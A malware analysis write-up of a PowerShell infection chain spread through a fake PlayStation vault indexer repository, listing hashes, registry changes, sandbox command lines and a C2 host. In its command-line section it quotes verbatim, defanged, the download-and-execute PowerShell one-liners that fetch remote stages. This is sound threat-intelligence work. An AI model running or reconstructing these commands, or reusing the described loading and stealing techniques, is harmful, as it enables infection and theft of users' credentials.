---
title: "Backdoor:Win32/Unknown!ps1 (Playstation 5 vault indexer)"
description: "A 69-byte PowerShell script (command1.ps1). Later stages are PowerShell and C# source, a 68,096-byte x64 DLL built with MinGW, and an 808,960-byte x64 executable with PDB name boavest.pdb and header timestamp 31 October 2026 09:14:26 (can be altered). The chain is associated with the GitHub repository huddaiami-rgb/playstation-vault-indexer. No earlier build or related family is named in the evidence."
authors: [Y2GX64]
category: Malware Analysis
date: 2026-11-29
---

*Analysis date: 24 to 29 November 2026. Based on the Triage report of 18 November 2026, two sandbox packet captures, a local packet capture, a Regshot comparison and static analysis of the recovered files. Network indicators are defanged.*

## Summary

The download link of a GitHub repository leads to a web page. The page instructs the reader to pause antivirus protection and run a PowerShell command. In the sandbox, a 69-byte script of the same form fetched a second script, which downloaded a PNG image holding two encrypted programs: a loader DLL and an executable. The executable ran inside `dllhost.exe`.

**In the Windows 10 sandbox run, six HTTP `POST` requests with the User-Agent `aiotziontz` were sent to `homaglofago[.]info` within about 3 seconds of the first one, carrying about 2.17 MB of request bodies.** The bodies are encrypted by the sample and were not decrypted, so their content is not established. Static analysis of a DLL recovered from the executable found strings and API references associated with collection of browser, browser-extension, Steam, Discord and Roblox data. No autostart entry was observed.

| | |
|---|---|
| Sample | `command1.ps1`, 69 B, PowerShell. Final executable: 808,960 B, PE32+ x86-64 |
| SHA-256 | `command1.ps1`: `98f98d243186cb0ba1103799ecaa75cc56b61f04a93df225d9551e13a031b799` (Triage report, confirmed by local hashing) |
| Detection-style name | Assigned for this analysis and not checked against a Microsoft detection. The compiled stages are x64 although the name reads `Win32`. No remote command channel was established, so the `Backdoor` type is not a finding |
| Header timestamp | Executable: 2026-10-31 09:14:26. Runner DLL: 2026-11-13 15:56:22. Recovered inner DLL: 2026-11-18 09:24:19 (all can be altered) |
| Environment | Triage sample 261118-pwejfsb17p, `win10v2004-20260911-en` and `win11-20260911-en`, score 8/10. Local Windows 10 VM, user `w10analysis` |
| Evidence | Triage PDF (28 pages), `triage_win10.pcapng` (5,926 frames, 329.8 s), `triage_win11.pcapng` (4,316 frames, 379.6 s), `ps5.pcapng` (1,955 frames, local), Regshot comparison, 18 screenshots, the recovered stage files, 512 decrypted strings of the inner DLL |

## Concepts used in this sample

- **`irm ... | iex`.** `Invoke-RestMethod` downloads text and `Invoke-Expression` runs it, so the script is not saved to a file first. Here `Invoke-Expression` is written as `&(gcm i*x)`.
- **PNG `tEXt` chunk.** A PNG image can carry named text fields. The script reads fields named `ekwgi`, `xk#####` and `bl#####` and joins them into two encrypted programs.
- **`Add-Type`.** A PowerShell command that compiles C# source while the script runs. In Windows PowerShell this starts `csc.exe` and writes temporary files.
- **Manual mapping.** Loading a program into memory without the Windows loader: allocating memory, copying sections, applying relocations and resolving imports.
- **Process hollowing.** Starting a process suspended, replacing its program image, redirecting its thread and resuming it.
- **App-Bound Encryption.** A Chrome protection that ties the key for stored cookies and passwords to the Chrome application.

## High-level overview

<figure class="art-fig art-diagram"><div class="fig-head"><div class="fig-title">Execution chain at a glance</div><div class="fig-sub">In order. A dashed marker means the stage was not observed</div></div><div class="fig-draw" role="img" aria-label="Step 1: Install page and pasted command. Not present in any capture. Step 2: PowerShell fetches and runs script stages. /update/ps-release (9,850 bytes), then an image of 1,172,105 bytes. Step 3: C# loader maps a runner DLL. csc.exe compiles the class; beacon /b/release is sent. Step 4: Runner starts dllhost.exe with the payload. Memory region in dllhost.exe matches the payload image size. Step 5: Writes into explorer.exe, then chrome.exe. Six POST requests to homaglofago.info in the Windows 10 run. Step 6: Clipboard replacement and follow-on files. Present in recovered code strings; not observed in any run. Step 6 is drawn dashed because it was not observed."><svg viewBox="0 0 600 372" width="600" height="372" aria-hidden="true" focusable="false" xmlns="http://www.w3.org/2000/svg" style="font-family:var(--sans);max-width:100%;height:auto"><path d="M11 26 L11 316" fill="none" stroke-width="1" style="stroke:var(--line)"/><circle cx="11" cy="26" r="7" style="fill:var(--bg);stroke:var(--ink-3)" stroke-width="1.2"/><text x="34" y="24" font-size="15" style="fill:var(--ink)">Install page and pasted command</text><text x="34" y="42" font-size="13" style="fill:var(--ink-3)">Not present in any capture</text><circle cx="11" cy="84" r="7" style="fill:var(--bg);stroke:var(--accent)" stroke-width="1.2"/><circle cx="11" cy="84" r="3" style="fill:var(--accent)"/><text x="34" y="82" font-size="15" style="fill:var(--ink)">PowerShell fetches and runs script stages</text><text x="34" y="100" font-size="13" style="fill:var(--ink-3)">/update/ps-release (9,850 bytes), then an image of 1,172,105 bytes</text><circle cx="11" cy="142" r="7" style="fill:var(--bg);stroke:var(--accent)" stroke-width="1.2"/><circle cx="11" cy="142" r="3" style="fill:var(--accent)"/><text x="34" y="140" font-size="15" style="fill:var(--ink)">C# loader maps a runner DLL</text><text x="34" y="158" font-size="13" style="fill:var(--ink-3)">csc.exe compiles the class; beacon /b/release is sent</text><circle cx="11" cy="200" r="7" style="fill:var(--bg);stroke:var(--accent)" stroke-width="1.2"/><circle cx="11" cy="200" r="3" style="fill:var(--accent)"/><text x="34" y="198" font-size="15" style="fill:var(--ink)">Runner starts dllhost.exe with the payload</text><text x="34" y="216" font-size="13" style="fill:var(--ink-3)">Memory region in dllhost.exe matches the payload image size</text><circle cx="11" cy="258" r="7" style="fill:var(--bg);stroke:var(--accent)" stroke-width="1.2"/><circle cx="11" cy="258" r="3" style="fill:var(--accent)"/><text x="34" y="256" font-size="15" style="fill:var(--ink)">Writes into explorer.exe, then chrome.exe</text><text x="34" y="274" font-size="13" style="fill:var(--ink-3)">Six POST requests to homaglofago.info in the Windows 10 run</text><circle cx="11" cy="316" r="7" style="fill:var(--bg);stroke:var(--ink-3);stroke-dasharray:3 3" stroke-width="1.2"/><text x="34" y="314" font-size="15" style="fill:var(--ink-3)">Clipboard replacement and follow-on files</text><text x="34" y="332" font-size="13" style="fill:var(--ink-3)">Present in recovered code strings; not observed in any run</text></svg></div></figure>

## Indicators of compromise

### Files

No `Downloaded` file was recorded: the scripts and the PNG were handled in memory. No exfiltration bundle was observed on disk. Triage memory dumps and named pipes are left out of this table.

| Path | Status | Hash | Role |
|---|---|---|---|
| `C:\Users\Admin\AppData\Local\Temp\__PSScriptPolicyTest_xpsequjv.grf.ps1` | Dropped | SHA-256 `96ad1146eb96877eab5942ae0736b82d8b5e2039a80d3d6932665c1a4c87dcf7` | Windows 10 run. Written by Windows PowerShell for its script policy check. Same hash in both runs. Not an indicator |
| `\??\c:\Users\Admin\AppData\Local\Temp\cnud4lzz\cnud4lzz.cmdline` | Dropped | SHA-256 `156ee18f8dda90e62136fde647799b2a76bb3085e10885f37c6bd2e092d3c6c7` | Windows 10 run. Compiler response file for `csc.exe` |
| `\??\c:\Users\Admin\AppData\Local\Temp\cnud4lzz\cnud4lzz.0.cs` | Dropped | SHA-256 `46a262c08a6482402c997efb56219dd838dd6d3301a440bf2b747bd08316d6f7` | Windows 10 run. C# source passed to `csc.exe` by `Add-Type`. Same hash in both runs |
| `\??\c:\Users\Admin\AppData\Local\Temp\cnud4lzz\CSC6B9F3488A3B84582A9668B98E36474FD.TMP` | Dropped | SHA-256 `957cedf1b2efb60c4ca246577c8ed469f68350ec45de9d267d91d48a48a2ac92` | Windows 10 run. Compiler intermediate file |
| `C:\Users\Admin\AppData\Local\Temp\RESE0D6.tmp` | Dropped | SHA-256 `d13c27fb17abb4ee6e34a28d90637d26cce45fdd6d10ccdbe2919112cc986220` | Windows 10 run. Compiler intermediate file |
| `C:\Users\Admin\AppData\Local\Temp\cnud4lzz\cnud4lzz.dll` | Dropped | SHA-256 `570738f8201cf07b3f6df342547e334685f4ede5a53d7b71ad99d5f32af02cde` | Windows 10 run. Assembly compiled by `csc.exe` from the C# source |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\cefa23fe-2fa7-461a-897b-ea09ea91f233.tmp` | Dropped | SHA-256 `e31ae9682ce6159276d5eeb864756a8069ffc87ebcb53e1f1166b3f102038069` | Windows 10 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Temp\__PSScriptPolicyTest_bndzg33w.0ca.ps1` | Dropped | SHA-256 `96ad1146eb96877eab5942ae0736b82d8b5e2039a80d3d6932665c1a4c87dcf7` | Windows 11 run. Written by Windows PowerShell for its script policy check. Same hash in both runs. Not an indicator |
| `\??\c:\Users\Admin\AppData\Local\Temp\oh2kojw2\oh2kojw2.cmdline` | Dropped | SHA-256 `63851f92da56376228a2a62aa9d3bd5887738baf63a15fcc3377b9467e0210c8` | Windows 11 run. Compiler response file for `csc.exe` |
| `\??\c:\Users\Admin\AppData\Local\Temp\oh2kojw2\oh2kojw2.0.cs` | Dropped | SHA-256 `46a262c08a6482402c997efb56219dd838dd6d3301a440bf2b747bd08316d6f7` | Windows 11 run. C# source passed to `csc.exe` by `Add-Type`. Same hash in both runs |
| `\??\c:\Users\Admin\AppData\Local\Temp\oh2kojw2\CSCBA680E45947E4AA7B1D372D4C65D7A.TMP` | Dropped | SHA-256 `8175276097425a99412d0f35d825bb4c86c7c93c0978701599259f830fe73f83` | Windows 11 run. Compiler intermediate file |
| `C:\Users\Admin\AppData\Local\Temp\RES9F87.tmp` | Dropped | SHA-256 `40f4c8175ca866e691f2c9c54385e746dfe7e61212a3bd3bbac52130c4c816bc` | Windows 11 run. Compiler intermediate file |
| `C:\Users\Admin\AppData\Local\Temp\oh2kojw2\oh2kojw2.dll` | Dropped | SHA-256 `9f2b5bba88d7d34a37ffb0bce9947735f259e1b613e031e98bfa978e9997b38f` | Windows 11 run. Assembly compiled by `csc.exe` from the C# source |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\8264c4bd-cfa9-4eae-b0d5-2e9f114765af.tmp` | Dropped | SHA-256 `5d553dc681f51363a39a296c2b700d75f299d426bce08af870704b1090e2b19c` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Default\Network\1e932540-5370-4366-9158-d4eb6c96eb7f.tmp` | Dropped | SHA-256 `4f53cda18c2baa0c0354bb5f9a3ecbe5ed12ab4d8e11ba873c2f11161202b945` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Default\e23475cb-2b88-456f-8a3d-8e57f9096aea.tmp` | Dropped | SHA-256 `4489f9e3e454748b3521eb214e0a5694d562cff3d9ff511cb456953c8f534c00` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Default\f042c039-4d21-4d65-a01d-45d74f5f7ae6.tmp` | Dropped | SHA-256 `bb7db0127502e449d88df8b1932fcc11cb36647e94f800d03b941b3d43638083` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\a810debc-7d47-4316-b811-7811a67c691b.tmp` | Dropped | SHA-256 `813facaa4b94729d2b44617982e0da782693739cadff705391918eec706b68cd` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Default\4b8d36fb-3b46-4775-a75e-73a400cbc27d.tmp` | Dropped | SHA-256 `4bfbe324691a23a534db53a22993451495e8f99857a002d285586cc0fc8ed7a5` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Default\ee6b9794-bec4-4e71-8c08-56615973c649.tmp` | Dropped | SHA-256 `6797d749f8f4f7ae441c3b56415611cbfaf71b99473f0b4b1e7a372cdc94d587` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Default\Service Worker\ScriptCache\index-dir\the-real-index` | Dropped | SHA-256 `edb3046de06a3cb5235c898a9284ebbb625f168dcbf11ed18b5e2f5d6807b9ff` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Default\Service Worker\ScriptCache\index-dir\temp-index` | Dropped | SHA-256 `347abc4411e14d974c2b0a43aa510f2ed1ee4024453571b7e6950e8736d75c4c` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\a8511f91-f792-4d71-9bd0-bee3027c5843.tmp` | Dropped | SHA-256 `a573a71a5e5306dc51b4b391e754c9e0af64b0a22863cb8639ecd4bcb9df0fd5` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\b5ba9b87-8faf-4a97-b26b-5d3db011597c.tmp` | Dropped | SHA-256 `d60737589ad873b1644758a28ee63a0fcf37762cfede67090e3b5b0ff8ac71d3` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Default\Network\0fbb8bdb-ed9c-4cd9-bdda-8b95fcee5ca0.tmp` | Dropped | SHA-256 `919c8d3afc225b39a40651b9fd908e697a2fd5e34feec76ee64ba6cee487f598` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Crashpad\settings.dat` | Dropped | SHA-256 `4130e0b99e86f3920bf45678858961e6ffe859b5d71e51567dd608695e5513b9` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Crashpad\reports\6efc64f7-ca13-4f86-949f-3c2e9aeea53c.dmp` | Dropped | SHA-256 `2f6c302128395fae664f4a80469539bf72f0c303fc6b93eca5b86d742f09fb93` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Users\Admin\AppData\Local\Google\Chrome\User Data\ba24885d-039a-48dc-b9e8-27dcd503fd28.tmp` | Dropped | SHA-256 `863dde4e80e92f61eee90c651361f569c823416783f15f31ae9a795befef8da8` | Windows 11 run. Listed in the Chrome profile directory; `chrome.exe` was running. Attribution to the sample is not established. Not harvested data |
| `C:\Program Files\senoritas\uelyuit.txt` | Modified | Not recorded | Triage: "File opened for modification" by `dllhost.exe`, both runs. Whether the file existed or content was written is not established |
| `C:\Program Files\ModifiableWindowsApps\uostind` | Modified | Not recorded | Triage: "File opened for modification" by `Explorer.EXE`, both runs. The path is a string in the recovered DLL. Content written is not established |
| `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | Pre-existing | Not recorded | Runs the script stages. Ships with Windows |
| `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe` | Pre-existing | Not recorded | Compiles the C# class. Part of .NET Framework |
| `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\cvtres.exe` | Pre-existing | Not recorded | Started by `csc.exe`. Part of .NET Framework |
| `C:\Windows\system32\dllhost.exe` | Pre-existing | Not recorded | Host process for the payload. Ships with Windows |
| `C:\Windows\Explorer.EXE` | Pre-existing | Not recorded | Written into by `dllhost.exe`. Ships with Windows |
| `C:\Program Files\Google\Chrome\Application\chrome.exe` | Pre-existing | Not recorded | Thread context set by `Explorer.EXE`. Installed in the sandbox image |
| `C:\Program Files\Google\Chrome\Application\140.0.7339.81\elevation_service.exe` | Pre-existing | Not recorded | Chrome service that started during the run. Installed with Chrome; its role in the chain is not established |

### Registry

No autostart (Run key), service or scheduled-task entry created by the sample was observed. Triage reported no Run key, and the local Regshot comparison (193 total changes) shows none.

| Key | Value | Purpose |
|---|---|---|
| `HKLM\SOFTWARE\Microsoft\Tracing\powershell_RASAPI32` | `EnableFileTracing`, `EnableAutoFileTracing`, `EnableConsoleTracing` = `0x00000000`; `FileTracingMask`, `ConsoleTracingMask` = `0xFFFF0000`; `MaxFileSize` = `0x00100000`; `FileDirectory` = `%windir%\tracing` | Local run. Created by Windows when PowerShell uses its networking components. Side effect, not persistence |
| `HKLM\SOFTWARE\Microsoft\Tracing\powershell_RASMANCS` | Same seven values | Same |
| `HKLM\SYSTEM\CurrentControlSet\Services\bam\State\UserSettings\S-1-5-21-3777368691-943496736-2945925315-1001` | `\Device\HarddiskVolume3\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` and `\Device\HarddiskVolume3\Windows\System32\dllhost.exe` | Local run. Windows execution record. Indicates both programs ran |
| `HKU\S-1-5-21-3777368691-943496736-2945925315-1001\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\FileExts\.ps1\OpenWithList` | `a` = `powershell.exe`, `MRUList` = `a` | Local run. Explorer record of how `.ps1` files were opened. Side effect |
| `\REGISTRY\MACHINE\HARDWARE\DESCRIPTION\System\BIOS` | `SystemProductName`, `SystemManufacturer` queried | Triage, by `chrome.exe`. Chrome behaviour; not attributed to the sample |
| `\REGISTRY\USER\S-1-5-21-2757962786-3770611029-2102435697-1000_Classes\Local Settings\Software\Microsoft\Windows\CurrentVersion\AppContainer\Mappings\S-1-15-2-620072444-2846605723-1118207114-1642104096-81213792-2370344205-2712285428` | Key created; `DisplayName` = `Chrome Sandbox`; `Moniker` = `cr.sb.odm3E4D1A088C1F6D498C84F3C86DE73CE49F82A104`; subkey `Children` created | Triage Windows 11, by `chrome.exe`. Chrome's own sandbox registration |

### Mutexes

Not recorded in the evidence used for this post. The Triage PDF has no mutex section, and Regshot does not record mutexes.

### Command lines

Verbatim from the Triage PDF, with line wrapping joined and URLs defanged. The `--gpu-preferences` value is shortened in the PDF itself. Command lines from the local run were not extracted.

```text
# Command shown on the install page (defanged; not run in the sandbox)
irm "hxxps://activator-tunnel[.]cc/update/install" | &(gcm i*x)
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm `"hxxps://activator-tunnel[.]cc/update/install`" | &(gcm i*x)"

# Content of command1.ps1, the file submitted to Triage
irm "hxxps://cdn.shell-activation[.]top/update/ps-release" | &(gcm i*x)

# Triage windows10 (behavioral1), every process in report order
C:\Windows\Explorer.EXE
powershell.exe -ExecutionPolicy bypass -File C:\Users\Admin\AppData\Local\Temp\command1.ps1
"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /noconfig /fullpaths @"C:\Users\Admin\AppData\Local\Temp\cnud4lzz\cnud4lzz.cmdline"
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:C:\Users\Admin\AppData\Local\Temp\RESE0D6.tmp" "c:\Users\Admin\AppData\Local\Temp\cnud4lzz\CSC6B9F3488A3B84582A9668B98E36474FD.TMP"
"C:\Windows\system32\dllhost.exe"
"C:\Windows\system32\dllhost.exe"
"C:\Program Files\Google\Chrome\Application\chrome.exe"
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=crashpad-handler "--user-data-dir=C:\Users\Admin\AppData\Local\Google\Chrome\User Data" /prefetch:4 --monitor-self-annotation=ptype=crashpad-handler "--database=C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Crashpad" "--metrics-dir=C:\Users\Admin\AppData\Local\Google\Chrome\User Data" --url=hxxps://clients2[.]google[.]com/cr/report --annotation=channel= --annotation=plat=Win64 --annotation=prod=Chrome --annotation=ver=140.0.7339.81 --initial-client-data=0xf8,0xfc,0x100,0xd4,0x104,0x7ff9c4e8c728,0x7ff9c4e8c734,0x7ff9c4e8c740
"C:\Program Files\Google\Chrome\Application\140.0.7339.81\elevation_service.exe"
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=utility --utility-sub-type=network.mojom.NetworkService --lang=en-US --service-sandbox-type=none --force-high-res-timeticks=disabled --metrics-shmem-handle=1560,i,13869497176458147112,16211263711978867284,524288 --field-trial-handle=3272,i,4234000257553112378,17859601189760470297,262144 --variations-seed-version=20260911-010032.103000-production --mojo-platform-channel-handle=3360 /prefetch:3
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=gpu-process --no-pre-read-main-dll --force-high-res-timeticks=disabled --gpu-preferences=SAAAAAAAAADgAAAIAAAAAAAAAAAAAGAAAQAAAAAAAAAEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAQAAAAAAAAABAAAAAAAAAACAAAAAAAAAAIAAAAAAAAA --metrics-shmem-handle=1676,i,733190927488664981,11247730793555909259,262144 --field-trial-handle=3272,i,4234000257553112378,17859601189760470297,262144 --variations-seed-version=20260911-010032.103000-production --mojo-platform-channel-handle=3264 /prefetch:2
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer --enable-dinosaur-easter-egg-alt-images --force-high-res-timeticks=disabled --video-capture-use-gpu-memory-buffer --lang=en-US --device-scale-factor=1 --num-raster-threads=4 --enable-main-frame-before-activation --renderer-client-id=5 --metrics-shmem-handle=2776,i,1802492213598602113,17119858231104187507,2097152 --field-trial-handle=3272,i,4234000257553112378,17859601189760470297,262144 --variations-seed-version=20260911-010032.103000-production --mojo-platform-channel-handle=3464 /prefetch:1
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=utility --utility-sub-type=storage.mojom.StorageService --lang=en-US --service-sandbox-type=service --force-high-res-timeticks=disabled --metrics-shmem-handle=2148,i,12740789686650590518,13166198765071835102,524288 --field-trial-handle=3272,i,4234000257553112378,17859601189760470297,262144 --variations-seed-version=20260911-010032.103000-production --mojo-platform-channel-handle=3396 /prefetch:8
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer --enable-dinosaur-easter-egg-alt-images --force-high-res-timeticks=disabled --video-capture-use-gpu-memory-buffer --lang=en-US --device-scale-factor=1 --num-raster-threads=4 --enable-main-frame-before-activation --renderer-client-id=6 --metrics-shmem-handle=2772,i,10504908530294997356,253239433387868918,2097152 --field-trial-handle=3272,i,4234000257553112378,17859601189760470297,262144 --variations-seed-version=20260911-010032.103000-production --mojo-platform-channel-handle=3432 /prefetch:1

# Triage windows11 (behavioral2), every process in report order
C:\Windows\Explorer.EXE
powershell.exe -ExecutionPolicy bypass -File C:\Users\Admin\AppData\Local\Temp\command1.ps1
"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /noconfig /fullpaths @"C:\Users\Admin\AppData\Local\Temp\oh2kojw2\oh2kojw2.cmdline"
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:C:\Users\Admin\AppData\Local\Temp\RES9F87.tmp" "c:\Users\Admin\AppData\Local\Temp\oh2kojw2\CSCBA680E45947E4AA7B1D372D4C65D7A.TMP"
"C:\Windows\system32\dllhost.exe"
"C:\Windows\system32\dllhost.exe"
"C:\Program Files\Google\Chrome\Application\chrome.exe"
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=crashpad-handler "--user-data-dir=C:\Users\Admin\AppData\Local\Google\Chrome\User Data" /prefetch:4 --monitor-self-annotation=ptype=crashpad-handler "--database=C:\Users\Admin\AppData\Local\Google\Chrome\User Data\Crashpad" "--metrics-dir=C:\Users\Admin\AppData\Local\Google\Chrome\User Data" --url=hxxps://clients2[.]google[.]com/cr/report --annotation=channel= --annotation=plat=Win64 --annotation=prod=Chrome --annotation=ver=140.0.7339.81 --initial-client-data=0xfc,0x100,0x104,0xd8,0x108,0x7fff3bf9c728,0x7fff3bf9c734,0x7fff3bf9c740
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=utility --utility-sub-type=network.mojom.NetworkService --lang=en-US --service-sandbox-type=none --force-high-res-timeticks=disabled --metrics-shmem-handle=2000,i,2192769330358144951,9742586153778324855,524288 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=2140 /prefetch:11
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=gpu-process --no-pre-read-main-dll --force-high-res-timeticks=disabled --gpu-preferences=SAAAAAAAAADgAAAIAAAAAAAAAAAAAGAAAQAAAAAAAAAEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAQAAAAAAAAABAAAAAAAAAACAAAAAAAAAAIAAAAAAAAA --metrics-shmem-handle=1648,i,11367640846780100452,9488989885689215954,262144 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=2108 /prefetch:2
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=utility --utility-sub-type=storage.mojom.StorageService --lang=en-US --service-sandbox-type=service --force-high-res-timeticks=disabled --metrics-shmem-handle=2424,i,13363279503552457614,15249272245192680960,524288 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=2436 /prefetch:13
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer --enable-dinosaur-easter-egg-alt-images --force-high-res-timeticks=disabled --video-capture-use-gpu-memory-buffer --lang=en-US --device-scale-factor=1 --num-raster-threads=4 --enable-main-frame-before-activation --renderer-client-id=6 --metrics-shmem-handle=3096,i,8865981711830144853,8127690252977103741,2097152 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=3132 /prefetch:1
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer --enable-dinosaur-easter-egg-alt-images --force-high-res-timeticks=disabled --video-capture-use-gpu-memory-buffer --lang=en-US --device-scale-factor=1 --num-raster-threads=4 --enable-main-frame-before-activation --renderer-client-id=5 --metrics-shmem-handle=3100,i,5030002385596756548,4804736052053904921,2097152 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=3152 /prefetch:1
"C:\Program Files\Google\Chrome\Application\140.0.7339.81\elevation_service.exe"
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer --extension-process --enable-dinosaur-easter-egg-alt-images --force-high-res-timeticks=disabled --video-capture-use-gpu-memory-buffer --lang=en-US --device-scale-factor=1 --num-raster-threads=4 --enable-main-frame-before-activation --renderer-client-id=7 --metrics-shmem-handle=3948,i,9082468702738415261,10657735793669581985,2097152 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=3896 /prefetch:9
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer --enable-dinosaur-easter-egg-alt-images --force-high-res-timeticks=disabled --disable-gpu-compositing --video-capture-use-gpu-memory-buffer --lang=en-US --device-scale-factor=1 --num-raster-threads=4 --enable-main-frame-before-activation --renderer-client-id=8 --metrics-shmem-handle=1656,i,16770353786666870820,14646768073202020483,2097152 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=4576 /prefetch:1
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=utility --utility-sub-type=chrome.mojom.ProcessorMetrics --lang=en-US --service-sandbox-type=none --force-high-res-timeticks=disabled --metrics-shmem-handle=5392,i,13254949768307403631,1243780934080798551,524288 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=5396 /prefetch:14
C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s NgcSvc
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=utility --utility-sub-type=chrome.mojom.UtilWin --lang=en-US --service-sandbox-type=none --message-loop-type-ui --force-high-res-timeticks=disabled --metrics-shmem-handle=5836,i,8616769266580041721,9051662934361874316,524288 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=5808 /prefetch:14
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=utility --utility-sub-type=chrome.mojom.UtilWin --lang=en-US --service-sandbox-type=none --message-loop-type-ui --force-high-res-timeticks=disabled --metrics-shmem-handle=5800,i,7461951026450959849,135297988627794925,524288 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=5892 /prefetch:14
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=utility --utility-sub-type=chrome.mojom.UtilWin --lang=en-US --service-sandbox-type=none --message-loop-type-ui --force-high-res-timeticks=disabled --metrics-shmem-handle=5804,i,9385773306671809679,2832325527236848168,524288 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=5900 /prefetch:14
